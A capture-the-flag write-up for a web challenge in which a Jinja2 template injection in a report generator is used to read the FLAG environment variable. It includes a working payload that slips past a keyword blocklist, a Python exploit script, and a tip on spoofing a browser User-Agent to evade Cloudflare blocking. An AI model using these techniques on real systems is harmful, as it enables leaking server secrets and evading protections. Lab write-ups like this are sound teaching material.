---
title: "Delos Console"
ctf: "L3m0nCTF"
date: 2026-11-28
category: web
difficulty: medium
points: 217
flag_format: "L3m0n{...}"
author: "novacreme"
---

# Delos Console

## What the form was actually doing

The incident-report template goes into a JSON body — `{ "template": "..." }` — and gets posted to `POST /generate`. I threw `{{7*7}}` at it first and got `49` back, so the template was being evaluated server-side. Jinja2, as it turned out.

There were two flag-shaped things lying around, and I fell for one of them. An HTML comment had `L3m0n{a8e6e4a65b5cceae552539429ec1d0d1}` in it, clearly labelled as a build-time fixture. And `{{ config }}` spilled a `SECRET_KEY` of `L3m0n{3e75431b325f3c5f5a7c0d071a91002c}`. I actually called that one the live flag at first. It isn't. Neither of them is accepted — the real flag is in the server's environment, under `FLAG`.

## The wrong turns, and the filter

When I started poking at real object traversal, the app answered `template rejected: forbidden pattern detected`. The `|attr` filter didn't even complain — it just quietly handed back an empty string. I mapped out what was blocked: `__globals__`, `os`, `environ`, `__mro__`, and the `attr` filter.

Two other things bit me, both my own doing. The first requests came back with Cloudflare error 1010 because I was using Python's default User-Agent; switching to a browser-looking UA sorted that. Then I tripped the report engine's rate limit and got handed a 120-second cooldown, so I had to slow down and wait between probes.

## What finally worked

`__getattribute__` was the hole the filter missed. And Jinja's `~` concatenation let me split the forbidden words so they never appeared as substrings in the raw template. Put together:

```python
import json
import urllib.request

url = "https://9725183ab31440a309583a56488b4a5d.l3m0nctf.xyz/generate"
template = (
    "{{ lipsum.__getattribute__('__glo'~'bals__')"
    "['o'~'s']['en'~'viron']['FLAG'] }}"
)
payload = json.dumps({"template": template}).encode()
req = urllib.request.Request(
    url,
    data=payload,
    headers={
        "Content-Type": "application/json",
        "User-Agent": "Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 "
                      "(KHTML, like Gecko) Chrome/130.0.0.0 Safari/537.36",
    },
)
print(json.loads(urllib.request.urlopen(req, timeout=20).read())["report"])
# L3m0n{9e8ea4004173a922a6b7b4df60806d53}
```

That printed the report with the real flag in it. Worth remembering for anyone scripting this: a burst of submissions gets you a 120-second cooldown, and a non-browser User-Agent gets you Cloudflare 1010.

## The flag

```
L3m0n{9e8ea4004173a922a6b7b4df60806d53}
```

## What I took from it

- Don't stop at the first flag-shaped string. Both the HTML-comment fixture and `config.SECRET_KEY` were decoys, and I nearly called the second one the answer.
- A blacklist that blocks `attr` can still miss `__getattribute__`, and `~` concatenation defeats substring matching.
- Infra details mattered here: a browser User-Agent got past Cloudflare 1010, and the 120-second cooldown meant pacing the requests.
